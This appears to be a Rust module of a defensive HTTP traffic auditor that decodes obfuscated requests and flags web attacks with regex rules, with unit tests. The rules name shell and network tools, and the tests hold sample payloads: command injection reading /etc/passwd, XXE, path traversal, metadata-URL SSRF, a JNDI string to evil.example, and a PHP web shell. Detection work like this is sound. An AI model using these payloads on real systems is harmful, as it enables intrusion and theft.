//! Full-position HTTP normalization/unwrapping and Web vulnerability detection matrix.

use std::collections::HashSet;
use std::sync::OnceLock;
use std::sync::atomic::{AtomicBool, Ordering};

use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::decode::{
    base64_decode_lenient, hex_decode_lenient, html_entity_decode, normalize_whitespace,
    strip_sql_comments, strip_sql_comments_impl, unicode_unescape, url_decode_bytes,
};
use crate::extract::is_dangerous_extension;
use crate::http::HttpTransaction;

/// Default per-surface scan byte cap (256 KB) to bound normalization memory/CPU.
pub const DEFAULT_MAX_SURFACE_BYTES: usize = 256 * 1024;

/// Web vulnerability category covered by the M2 rule matrix.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
pub enum WebVulnCategory {
    Sqli,
    Rce,
    Ssti,
    Xss,
    Ssrf,
    Xxe,
    Lfi,
    FileUpload,
    Deserialization,
    InfoLeak,
}

impl WebVulnCategory {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Sqli => "SQL 注入",
            Self::Rce => "命令注入 / RCE",
            Self::Ssti => "模板注入 (SSTI)",
            Self::Xss => "跨站脚本 (XSS)",
            Self::Ssrf => "SSRF",
            Self::Xxe => "XXE",
            Self::Lfi => "路径穿越 / LFI",
            Self::FileUpload => "危险文件上传",
            Self::Deserialization => "反序列化",
            Self::InfoLeak => "敏感信息 / 线索",
        }
    }
}

/// Finding severity level.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Low => "低",
            Self::Medium => "中",
            Self::High => "高",
            Self::Critical => "危急",
        }
    }
}

/// One Web vulnerability finding preserving raw input, peeled plaintext, and decode chain.
#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct WebFinding {
    pub stream_id: u32,
    /// 1-based Wireshark-style frame number.
    pub frame_number: Option<u32>,
    pub method: String,
    pub path: String,
    pub status: Option<u16>,
    pub location: String,
    pub category: WebVulnCategory,
    pub severity: Severity,
    pub rule: String,
    pub raw_excerpt: String,
    pub decoded_excerpt: String,
    pub decode_chain: Vec<String>,
}

struct AuditRule {
    category: WebVulnCategory,
    severity: Severity,
    name: &'static str,
    regex: Regex,
    allow_in_response: bool,
}

fn compiled_rules() -> &'static [AuditRule] {
    static RULES: OnceLock<Vec<AuditRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        let defs: &[(WebVulnCategory, Severity, &str, &str, bool)] = &[
            // SQLi
            (
                WebVulnCategory::Sqli,
                Severity::High,
                "SQLi UNION SELECT",
                r"(?i)\bunion\s+(?:all\s+)?select\b",
                false,
            ),
            (
                WebVulnCategory::Sqli,
                Severity::High,
                "SQLi Boolean/Tautology",
                r#"(?i)(?:'|")\s*(?:or|and)\s+(?:\d+\s*=\s*\d+|'[^']*'\s*=\s*'[^']*'|true\b)"#,
                false,
            ),
            (
                WebVulnCategory::Sqli,
                Severity::High,
                "SQLi Time-Based/Blind",
                r"(?i)\b(?:sleep|pg_sleep|benchmark)\s*\(|\bwaitfor\s+delay\b",
                false,
            ),
            (
                WebVulnCategory::Sqli,
                Severity::High,
                "SQLi Error/Schema Probe",
                r"(?i)\b(?:information_schema|extractvalue\s*\(|updatexml\s*\(|load_file\s*\(|into\s+(?:outfile|dumpfile))\b",
                false,
            ),
            (
                WebVulnCategory::Sqli,
                Severity::High,
                "SQLi Blind Extraction",
                r"(?i)\b(?:ascii|ord)\s*\(\s*(?:substr|substring|mid)\s*\(",
                false,
            ),
            (
                WebVulnCategory::Sqli,
                Severity::Medium,
                "SQL Error Leak",
                r"(?i)(?:you have an error in your sql syntax|warning:\s*mysql_|ora-\d{5}|pg::syntaxerror|sqlite_error|unclosed quotation mark after the character string)",
                true,
            ),
            // RCE / Command injection (avoid matching SQL backtick identifiers like `wp_users`.`ID`)
            (
                WebVulnCategory::Rce,
                Severity::Critical,
                "RCE Shell Metachar Command",
                r"(?i)(?:;|\|\||&&|\||\$\()\s*(?:id|whoami|uname|cat|ls|pwd|curl|wget|nc|ncat|bash|sh|python3?|perl|php|powershell|cmd(?:\.exe)?|certutil)\b|(?-i:`(?:id|whoami|uname|cat|ls|pwd|curl|wget|nc|ncat|bash|sh|python3?|perl|php|powershell)(?:\s+[^`]*)?`)",
                false,
            ),
            (
                WebVulnCategory::Rce,
                Severity::Critical,
                "RCE Eval/Exec Sink",
                r"(?i)\b(?:system|shell_exec|passthru|popen|proc_open|exec|eval|assert)\s*\(",
                false,
            ),
            (
                WebVulnCategory::Rce,
                Severity::Critical,
                "RCE JNDI/Log4Shell",
                r"(?i)\$\{\s*jndi\s*:\s*(?:ldap|ldaps|rmi|dns|iiop)://",
                false,
            ),
            (
                WebVulnCategory::Rce,
                Severity::High,
                "RCE Command Output Leak",
                r"(?i)\buid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)",
                true,
            ),
            // SSTI
            (
                WebVulnCategory::Ssti,
                Severity::Critical,
                "SSTI Jinja/Twig/Velocity",
                r"(?i)\{\{[^}]{0,120}(?:__class__|__mro__|__subclasses__|__globals__|config\.|cycler|lipsum|request\.application|\d+\s*\*\s*\d+)[^}]{0,120}\}\}",
                false,
            ),
            (
                WebVulnCategory::Ssti,
                Severity::High,
                "SSTI EL/OGNL/SpEL",
                r"(?i)(?:\$\{|#\{)[^}]{0,120}(?:T\(|Runtime|ProcessBuilder|getClass|java\.lang)[^}]{0,120}\}",
                false,
            ),
            // XSS
            (
                WebVulnCategory::Xss,
                Severity::Medium,
                "XSS Script Tag",
                r"(?i)<\s*script\b[^>]*>",
                false,
            ),
            (
                WebVulnCategory::Xss,
                Severity::Medium,
                "XSS Event Handler/JS URI",
                r#"(?i)(?:on(?:error|load|mouseover|click|focus|toggle)\s*=|javascript\s*:)"#,
                false,
            ),
            // SSRF
            (
                WebVulnCategory::Ssrf,
                Severity::High,
                "SSRF Internal/Metadata URL",
                r"(?i)(?:https?|file|gopher|dict|ftp)://(?:127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|169\.254\.169\.254|metadata\.google\.internal)(?::\d+|/|$)",
                false,
            ),
            (
                WebVulnCategory::Ssrf,
                Severity::High,
                "SSRF Dangerous Scheme",
                r"(?i)\b(?:gopher|dict|file)://[^\s'<>]+",
                false,
            ),
            // XXE
            (
                WebVulnCategory::Xxe,
                Severity::Critical,
                "XXE External Entity",
                r"(?i)<!DOCTYPE\b[^>]{0,200}<!ENTITY\b[^>]{0,200}\b(?:SYSTEM|PUBLIC)\b",
                false,
            ),
            // LFI / Path traversal (detect single-level traversal too)
            (
                WebVulnCategory::Lfi,
                Severity::High,
                "LFI Path Traversal",
                r"(?i)\.\.[\\/]",
                false,
            ),
            (
                WebVulnCategory::Lfi,
                Severity::High,
                "LFI Sensitive File/Wrapper",
                r"(?i)(?:/etc/(?:passwd|shadow|hosts)|/proc/self/(?:environ|cmdline)|windows[\\/]win\.ini|php://(?:filter|input|expect))",
                false,
            ),
            (
                WebVulnCategory::Lfi,
                Severity::High,
                "LFI /etc/passwd Echo",
                r"root:x:0:0:root:",
                true,
            ),
            // Deserialization
            (
                WebVulnCategory::Deserialization,
                Severity::Critical,
                "Java Serialized Object",
                r"(?:rO0AB[A-Za-z0-9+/]{8,}|aced0005)",
                false,
            ),
            (
                WebVulnCategory::Deserialization,
                Severity::Critical,
                "PHP Object Injection",
                r#"\bO:\d+:"[^"]{1,64}":\d+:\{"#,
                false,
            ),
            (
                WebVulnCategory::Deserialization,
                Severity::Critical,
                "Python Pickle/PyYAML",
                r"(?i)(?:!!python/object|cos\nsystem|cposix\nsystem|\b__reduce__\b)",
                false,
            ),
        ];
        defs.iter()
            .map(|&(category, severity, name, pat, allow_in_response)| AuditRule {
                category,
                severity,
                name,
                regex: Regex::new(pat).expect("valid web audit regex"),
                allow_in_response,
            })
            .collect()
    })
}

fn strip_sql_comments_join(input: &str) -> String {
    strip_sql_comments_impl(input, false)
}

fn truncate_str_bytes(s: &str, max_bytes: usize) -> (&str, bool) {
    if s.len() <= max_bytes {
        return (s, false);
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    (&s[..end], true)
}

fn find_raw_excerpt(raw: &str, matched: &str) -> String {
    let m = matched.trim();
    if !m.is_empty() {
        let raw_low = raw.to_ascii_lowercase();
        let m_low = m.to_ascii_lowercase();
        if let Some(pos) = raw_low.find(&m_low) {
            return excerpt_around(raw, pos, (pos + m_low.len()).min(raw.len()));
        }
        // Try a distinctive token from the match (e.g., for URL/comment-obfuscated payloads).
        for tok in m_low
            .split(|c: char| !c.is_ascii_alphanumeric() && c != '_' && c != '.' && c != '/')
            .filter(|t| t.len() >= 4)
        {
            if let Some(pos) = raw_low.find(tok) {
                return excerpt_around(raw, pos, (pos + tok.len()).min(raw.len()));
            }
        }
    }
    let head = excerpt_around(raw, 0, raw.len().min(100));
    if raw.contains('%') || raw.contains("&#") || raw.contains("\\u") {
        format!("[编码载荷] {head}")
    } else {
        head
    }
}

fn excerpt_around(text: &str, start: usize, end: usize) -> String {
    let before: String = text[..start]
        .chars()
        .rev()
        .take(36)
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
        .collect();
    let after: String = text[end..].chars().take(64).collect();
    format!("{before}{}{after}", &text[start..end]).replace(['\r', '\n'], " ")
}

fn embedded_tokens_decoded(text: &str) -> Vec<(String, String)> {
    static B64_RE: OnceLock<Regex> = OnceLock::new();
    static HEX_RE: OnceLock<Regex> = OnceLock::new();
    let b64_re =
        B64_RE.get_or_init(|| Regex::new(r"[A-Za-z0-9+/]{16,}={0,2}").expect("valid b64 regex"));
    let hex_re =
        HEX_RE.get_or_init(|| Regex::new(r"\b[0-9a-fA-F]{20,}\b").expect("valid hex regex"));
    let mut out = Vec::new();
    for m in b64_re.find_iter(text).take(16) {
        if let Ok(bytes) = base64_decode_lenient(m.as_str().as_bytes())
            && bytes.len() >= 6
            && bytes
                .iter()
                .all(|&b| b.is_ascii_graphic() || b.is_ascii_whitespace())
        {
            out.push((
                "Base64".to_string(),
                String::from_utf8_lossy(&bytes).into_owned(),
            ));
        }
    }
    for m in hex_re.find_iter(text).take(16) {
        let tok = m.as_str();
        if tok.len().is_multiple_of(2)
            && let Ok(bytes) = hex_decode_lenient(tok.as_bytes())
            && bytes.len() >= 6
            && bytes
                .iter()
                .all(|&b| b.is_ascii_graphic() || b.is_ascii_whitespace())
        {
            out.push((
                "Hex".to_string(),
                String::from_utf8_lossy(&bytes).into_owned(),
            ));
        }
    }
    out
}

/// Produce normalized candidate views of `raw`, each annotated with the decode steps applied.
pub fn normalize_for_audit(raw: &str) -> Vec<(Vec<String>, String)> {
    let mut views: Vec<(Vec<String>, String)> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    let mut push = |steps: Vec<String>, text: String| {
        if !text.is_empty() && seen.insert(text.clone()) {
            views.push((steps, text));
        }
    };

    push(vec!["raw".to_string()], raw.to_string());

    let mut cur = raw.to_string();
    let mut chain = Vec::new();
    for round in 0..3 {
        let next_bytes = url_decode_bytes(cur.as_bytes());
        let next = String::from_utf8_lossy(&next_bytes).into_owned();
        if next == cur {
            break;
        }
        chain.push(format!("URL#{}", round + 1));
        cur = next;
        push(chain.clone(), cur.clone());
    }

    let html = html_entity_decode(&cur);
    if html != cur {
        chain.push("HTML实体".to_string());
        cur = html;
        push(chain.clone(), cur.clone());
    }

    let uni = unicode_unescape(&cur);
    if uni != cur {
        chain.push("Unicode".to_string());
        cur = uni;
        push(chain.clone(), cur.clone());
    }

    let no_sql = strip_sql_comments(&cur);
    if no_sql != cur {
        let mut space_chain = chain.clone();
        space_chain.push("SQL注释剥离(空格)".to_string());
        let space_ws = normalize_whitespace(&no_sql);
        push(space_chain, space_ws);

        // Also try joining adjacent tokens (`un/**/ion` -> `union`).
        let joined = strip_sql_comments_join(&cur);
        let mut join_chain = chain.clone();
        join_chain.push("SQL注释剥离(拼接)".to_string());
        let join_ws = normalize_whitespace(&joined);
        push(join_chain, join_ws);

        chain.push("SQL注释剥离".to_string());
        cur = no_sql;
    }

    let ws = normalize_whitespace(&cur);
    if ws != cur {
        chain.push("空白归一化".to_string());
        cur = ws;
        push(chain.clone(), cur.clone());
    }

    for (enc, decoded) in embedded_tokens_decoded(&cur) {
        let mut sub_chain = chain.clone();
        sub_chain.push(enc);
        let norm = normalize_whitespace(&strip_sql_comments(&decoded));
        push(sub_chain, norm);
    }

    views
}

#[allow(clippy::too_many_arguments)]
fn scan_surface(
    txn: &HttpTransaction,
    frame_number: Option<u32>,
    location: &str,
    raw: &str,
    is_response: bool,
    is_comment: bool,
    seen: &mut HashSet<(u32, String, &'static str)>,
    seen_dedup_key: &mut HashSet<(u32, &'static str, String)>,
    out: &mut Vec<WebFinding>,
    max_findings: usize,
    cancel: Option<&AtomicBool>,
) {
    if raw.trim().is_empty() || out.len() >= max_findings {
        return;
    }
    if cancel.is_some_and(|c| c.load(Ordering::Relaxed)) {
        return;
    }
    let (bounded_raw, was_truncated) = truncate_str_bytes(raw, DEFAULT_MAX_SURFACE_BYTES);
    let is_ie_cond_comment = is_comment && {
        let low = bounded_raw.trim_start().to_ascii_lowercase();
        low.starts_with("[if ") && low.contains("<![endif]")
    };
    let rules = compiled_rules();
    let views = normalize_for_audit(bounded_raw);
    for (chain, text) in &views {
        if cancel.is_some_and(|c| c.load(Ordering::Relaxed)) {
            return;
        }
        for rule in rules {
            if out.len() >= max_findings {
                return;
            }
            if is_response && !is_comment && !rule.allow_in_response {
                continue;
            }
            // Skip benign IE conditional comments (e.g. WordPress html5shiv) for <script> tag rule.
            if is_ie_cond_comment && rule.name == "XSS Script Tag" {
                continue;
            }
            if let Some(m) = rule.regex.find(text) {
                let match_str = m.as_str();
                let key = (txn.stream_id, location.to_string(), rule.name);
                // Deduplicate identical rule+match across multipart UploadBody vs raw POST Body,
                // only when the match does not appear more times in raw POST Body than in uploads.
                let match_low = match_str.trim().to_ascii_lowercase();
                let is_multipart_dup = location == "POST Body"
                    && !txn.uploads.is_empty()
                    && !match_low.is_empty()
                    && seen_dedup_key.contains(&(txn.stream_id, rule.name, match_low.clone()))
                    && {
                        let body_hits = text.to_ascii_lowercase().matches(&match_low).count();
                        let upload_hits: usize = txn
                            .uploads
                            .iter()
                            .map(|u| {
                                String::from_utf8_lossy(&u.data)
                                    .to_ascii_lowercase()
                                    .matches(&match_low)
                                    .count()
                            })
                            .sum();
                        upload_hits >= body_hits && body_hits > 0
                    };
                if is_multipart_dup {
                    continue;
                }
                if seen.insert(key) {
                    if location.starts_with("UploadBody:") {
                        seen_dedup_key.insert((txn.stream_id, rule.name, match_low));
                    }
                    let mut decode_chain = chain.clone();
                    if was_truncated {
                        decode_chain.push(format!("截断至{}KB", DEFAULT_MAX_SURFACE_BYTES / 1024));
                    }
                    let (category, severity, rule_label) = if is_comment && !rule.allow_in_response
                    {
                        (
                            WebVulnCategory::InfoLeak,
                            Severity::Medium,
                            format!("{} (注释内降级)", rule.name),
                        )
                    } else {
                        (rule.category, rule.severity, rule.name.to_string())
                    };
                    out.push(WebFinding {
                        stream_id: txn.stream_id,
                        frame_number,
                        method: txn.method.clone(),
                        path: txn.path.clone(),
                        status: txn.status,
                        location: location.to_string(),
                        category,
                        severity,
                        rule: rule_label,
                        raw_excerpt: find_raw_excerpt(bounded_raw, match_str),
                        decoded_excerpt: excerpt_around(text, m.start(), m.end()),
                        decode_chain,
                    });
                }
            }
        }
    }
}

fn extract_html_comments(text: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(start) = rest.find("<!--") {
        let after = &rest[start + 4..];
        if let Some(end) = after.find("-->") {
            out.push(&after[..end]);
            rest = &after[end + 3..];
        } else {
            break;
        }
    }
    out
}

/// Audit all HTTP transactions across URI, query, headers, request body, uploads,
/// and abnormal response bodies (including HTML comments and fake-404 echoes).
pub fn audit_http_transactions(txns: &[HttpTransaction], max_findings: usize) -> Vec<WebFinding> {
    audit_http_transactions_cancellable(txns, max_findings, None)
}

/// Cancellable variant of [`audit_http_transactions`] enforcing per-surface byte caps.
pub fn audit_http_transactions_cancellable(
    txns: &[HttpTransaction],
    max_findings: usize,
    cancel: Option<&AtomicBool>,
) -> Vec<WebFinding> {
    if max_findings == 0 {
        return Vec::new();
    }
    let mut out = Vec::new();
    let mut seen: HashSet<(u32, String, &'static str)> = HashSet::new();
    let mut seen_dedup_key: HashSet<(u32, &'static str, String)> = HashSet::new();

    for txn in txns {
        if out.len() >= max_findings || cancel.is_some_and(|c| c.load(Ordering::Relaxed)) {
            break;
        }
        let req_frame = txn.request_frame.map(|f| f.saturating_add(1));
        let resp_frame = txn.response_frame.map(|f| f.saturating_add(1));

        // URI & Query
        scan_surface(
            txn,
            req_frame,
            "URI",
            &txn.path,
            false,
            false,
            &mut seen,
            &mut seen_dedup_key,
            &mut out,
            max_findings,
            cancel,
        );
        if !txn.query.is_empty() {
            scan_surface(
                txn,
                req_frame,
                "Query",
                &txn.query,
                false,
                false,
                &mut seen,
                &mut seen_dedup_key,
                &mut out,
                max_findings,
                cancel,
            );
        }

        // All request headers
        for (k, v) in &txn.req_headers {
            if k.eq_ignore_ascii_case("content-length")
                || k.eq_ignore_ascii_case("accept-encoding")
                || k.eq_ignore_ascii_case("connection")
            {
                continue;
            }
            let loc = format!("Header:{k}");
            scan_surface(
                txn,
                req_frame,
                &loc,
                v,
                false,
                false,
                &mut seen,
                &mut seen_dedup_key,
                &mut out,
                max_findings,
                cancel,
            );
        }

        // Multipart uploads (scanned before raw POST Body so UploadBody:<filename> wins dedup)
        for upload in &txn.uploads {
            if out.len() >= max_findings || cancel.is_some_and(|c| c.load(Ordering::Relaxed)) {
                break;
            }
            if is_dangerous_extension(&upload.filename) {
                let loc = format!("Upload:{}", upload.filename);
                if seen.insert((txn.stream_id, loc.clone(), "Dangerous Upload Extension")) {
                    out.push(WebFinding {
                        stream_id: txn.stream_id,
                        frame_number: req_frame,
                        method: txn.method.clone(),
                        path: txn.path.clone(),
                        status: txn.status,
                        location: loc,
                        category: WebVulnCategory::FileUpload,
                        severity: Severity::Critical,
                        rule: "Dangerous Upload Extension".to_string(),
                        raw_excerpt: format!(
                            "filename={} ({}, {} B)",
                            upload.filename,
                            upload.content_type,
                            upload.data.len()
                        ),
                        decoded_excerpt: upload.filename.clone(),
                        decode_chain: vec!["multipart".to_string()],
                    });
                }
            }
            if !upload.data.is_empty() && upload.data.len() <= 512 * 1024 {
                let content = String::from_utf8_lossy(&upload.data);
                let loc = format!("UploadBody:{}", upload.filename);
                scan_surface(
                    txn,
                    req_frame,
                    &loc,
                    &content,
                    false,
                    false,
                    &mut seen,
                    &mut seen_dedup_key,
                    &mut out,
                    max_findings,
                    cancel,
                );
            }
        }

        // Request body
        if !txn.req_body.is_empty() {
            let body = String::from_utf8_lossy(&txn.req_body);
            scan_surface(
                txn,
                req_frame,
                "POST Body",
                &body,
                false,
                false,
                &mut seen,
                &mut seen_dedup_key,
                &mut out,
                max_findings,
                cancel,
            );
        }

        // Response body leaks, HTML comments, and fake-404 hidden echoes
        if !txn.resp_body.is_empty() {
            let resp_text = String::from_utf8_lossy(&txn.resp_body);
            let (bounded_resp, _) = truncate_str_bytes(&resp_text, DEFAULT_MAX_SURFACE_BYTES);
            let is_404 = txn.status == Some(404);
            scan_surface(
                txn,
                resp_frame,
                if is_404 {
                    "Fake-404 Body"
                } else {
                    "Response Body"
                },
                bounded_resp,
                true,
                false,
                &mut seen,
                &mut seen_dedup_key,
                &mut out,
                max_findings,
                cancel,
            );
            for comment in extract_html_comments(bounded_resp).into_iter().take(32) {
                scan_surface(
                    txn,
                    resp_frame,
                    "Response Comment",
                    comment,
                    true,
                    true,
                    &mut seen,
                    &mut seen_dedup_key,
                    &mut out,
                    max_findings,
                    cancel,
                );
                let low = comment.to_ascii_lowercase();
                if low.contains("flag{") || low.contains("ctf{") {
                    let loc = "Response Comment".to_string();
                    if seen.insert((txn.stream_id, loc.clone(), "Hidden Flag in HTML Comment")) {
                        let ex = find_raw_excerpt(comment, "flag{");
                        let ex = if low.contains("flag{") {
                            ex
                        } else {
                            find_raw_excerpt(comment, "ctf{")
                        };
                        out.push(WebFinding {
                            stream_id: txn.stream_id,
                            frame_number: resp_frame,
                            method: txn.method.clone(),
                            path: txn.path.clone(),
                            status: txn.status,
                            location: loc,
                            category: WebVulnCategory::InfoLeak,
                            severity: Severity::Medium,
                            rule: "Hidden Flag in HTML Comment".to_string(),
                            raw_excerpt: ex.clone(),
                            decoded_excerpt: ex,
                            decode_chain: vec!["html-comment".to_string()],
                        });
                    }
                }
            }
        }
    }

    // Sort highest severity first, then frame number.
    out.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.frame_number.cmp(&b.frame_number))
    });
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::http::MultipartFile;

    fn mk_txn(path: &str, query: &str, req_body: &[u8]) -> HttpTransaction {
        HttpTransaction {
            stream_id: 1,
            host: "target".to_string(),
            method: "GET".to_string(),
            path: path.to_string(),
            query: query.to_string(),
            status: Some(200),
            req_body: req_body.to_vec(),
            request_frame: Some(0),
            response_frame: Some(1),
            ..HttpTransaction::default()
        }
    }

    #[test]
    fn detects_double_url_and_comment_obfuscated_sqli() {
        let txn = mk_txn(
            "/item",
            "id=1%2520un%252f%252a%252a%252fion%2520select%25201,2",
            b"",
        );
        let findings = audit_http_transactions(&[txn], 32);
        assert!(
            findings.iter().any(|f| f.category == WebVulnCategory::Sqli),
            "findings={findings:?}"
        );
    }

    #[test]
    fn detects_rce_ssti_xss_ssrf_xxe_lfi_upload_and_deser() {
        let mut txns =
            vec![
            mk_txn("/run", "cmd=1;cat%20/etc/passwd", b""),
            mk_txn("/tpl", "name=%7B%7B7*7%7D%7D", b""),
            mk_txn("/s", "q=%3Cscript%3Ealert(1)%3C/script%3E", b""),
            mk_txn("/fetch", "url=http://169.254.169.254/latest/meta-data/", b""),
            mk_txn(
                "/xml",
                "",
                br#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#,
            ),
            mk_txn("/dl", "f=../../../../etc/passwd", b""),
            mk_txn("/deser", "p=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", b""),
        ];
        let mut up = mk_txn("/upload", "", b"");
        up.method = "POST".to_string();
        up.uploads.push(MultipartFile {
            field_name: "file".to_string(),
            filename: "shell.php".to_string(),
            content_type: "application/octet-stream".to_string(),
            data: b"<?php system($_GET['c']); ?>".to_vec(),
        });
        txns.push(up);

        let findings = audit_http_transactions(&txns, 100);
        for cat in [
            WebVulnCategory::Rce,
            WebVulnCategory::Ssti,
            WebVulnCategory::Xss,
            WebVulnCategory::Ssrf,
            WebVulnCategory::Xxe,
            WebVulnCategory::Lfi,
            WebVulnCategory::FileUpload,
            WebVulnCategory::Deserialization,
        ] {
            assert!(
                findings.iter().any(|f| f.category == cat),
                "missing category {cat:?} in {findings:?}"
            );
        }
    }

    #[test]
    fn detects_jndi_in_user_agent_header() {
        let mut txn = mk_txn("/", "", b"");
        txn.req_headers.push((
            "User-Agent".to_string(),
            "${jndi:ldap://evil.example/a}".to_string(),
        ));
        let findings = audit_http_transactions(&[txn], 16);
        assert!(
            findings
                .iter()
                .any(|f| f.location == "Header:User-Agent" && f.category == WebVulnCategory::Rce),
            "findings={findings:?}"
        );
    }

    #[test]
    fn benign_page_does_not_trigger_false_positives() {
        let mut txn = mk_txn("/about", "page=1", b"");
        txn.resp_body = b"<html><!--[if lt IE 9]><script src='/html5.js'></script><![endif]--><body><script src='/app.js'></script><p>Please select an item</p></body></html>".to_vec();
        let findings = audit_http_transactions(&[txn], 16);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    #[test]
    fn detects_single_level_path_traversal_and_url_encoded() {
        let t1 = mk_txn("/dl", "f=../secret.txt", b"");
        let t2 = mk_txn("/dl", "f=..%2fsecret.txt", b"");
        for txn in [t1, t2] {
            let findings = audit_http_transactions(&[txn], 16);
            assert!(
                findings.iter().any(|f| f.category == WebVulnCategory::Lfi),
                "expected LFI finding, got {findings:?}"
            );
        }
    }

    #[test]
    fn long_body_raw_excerpt_centers_on_payload() {
        let mut body = vec![b'A'; 400];
        body.extend_from_slice(b" union select 1,2,3");
        let txn = mk_txn("/search", "", &body);
        let findings = audit_http_transactions(&[txn], 16);
        let sqli = findings
            .iter()
            .find(|f| f.rule == "SQLi UNION SELECT")
            .expect("expected SQLi finding");
        assert!(
            sqli.raw_excerpt
                .to_ascii_lowercase()
                .contains("union select"),
            "raw_excerpt missing payload: {}",
            sqli.raw_excerpt
        );
    }

    #[test]
    fn html_comment_flag_uses_info_leak_and_multipart_deduplicates() {
        let mut resp_txn = mk_txn("/index", "", b"");
        resp_txn.resp_body = b"<html><!-- note: flag{hidden_in_comment} --></html>".to_vec();
        let resp_findings = audit_http_transactions(&[resp_txn], 16);
        let flag = resp_findings
            .iter()
            .find(|f| f.rule == "Hidden Flag in HTML Comment")
            .expect("expected hidden flag finding");
        assert_eq!(flag.category, WebVulnCategory::InfoLeak);

        let mut up = mk_txn("/upload", "", b"<?php system($_GET['c']); ?>");
        up.method = "POST".to_string();
        up.uploads.push(MultipartFile {
            field_name: "file".to_string(),
            filename: "shell.php".to_string(),
            content_type: "application/octet-stream".to_string(),
            data: b"<?php system($_GET['c']); ?>".to_vec(),
        });
        let up_findings = audit_http_transactions(&[up], 32);
        let rce_count = up_findings
            .iter()
            .filter(|f| f.rule == "RCE Eval/Exec Sink")
            .count();
        assert_eq!(
            rce_count, 1,
            "expected deduped RCE finding: {up_findings:?}"
        );
    }

    #[test]
    fn cancel_flag_stops_web_audit() {
        let cancel = AtomicBool::new(true);
        let txn = mk_txn("/dl", "f=../../../../etc/passwd", b"");
        let findings = audit_http_transactions_cancellable(&[txn], 16, Some(&cancel));
        assert!(findings.is_empty());
    }

    #[test]
    fn multipart_dedup_keeps_post_body_when_extra_occurrence_exists() {
        let mut txn = mk_txn(
            "/upload",
            "",
            b"<?php system($_GET['c']); ?>&extra=<?php system($_GET['c']); ?>",
        );
        txn.method = "POST".to_string();
        txn.uploads.push(MultipartFile {
            field_name: "file".to_string(),
            filename: "shell.php".to_string(),
            content_type: "application/octet-stream".to_string(),
            data: b"<?php system($_GET['c']); ?>".to_vec(),
        });
        let findings = audit_http_transactions(&[txn], 32);
        let rce_locs: Vec<&str> = findings
            .iter()
            .filter(|f| f.rule == "RCE Eval/Exec Sink")
            .map(|f| f.location.as_str())
            .collect();
        assert!(
            rce_locs.contains(&"UploadBody:shell.php") && rce_locs.contains(&"POST Body"),
            "expected both upload and extra POST body hit: {rce_locs:?}"
        );
    }
}
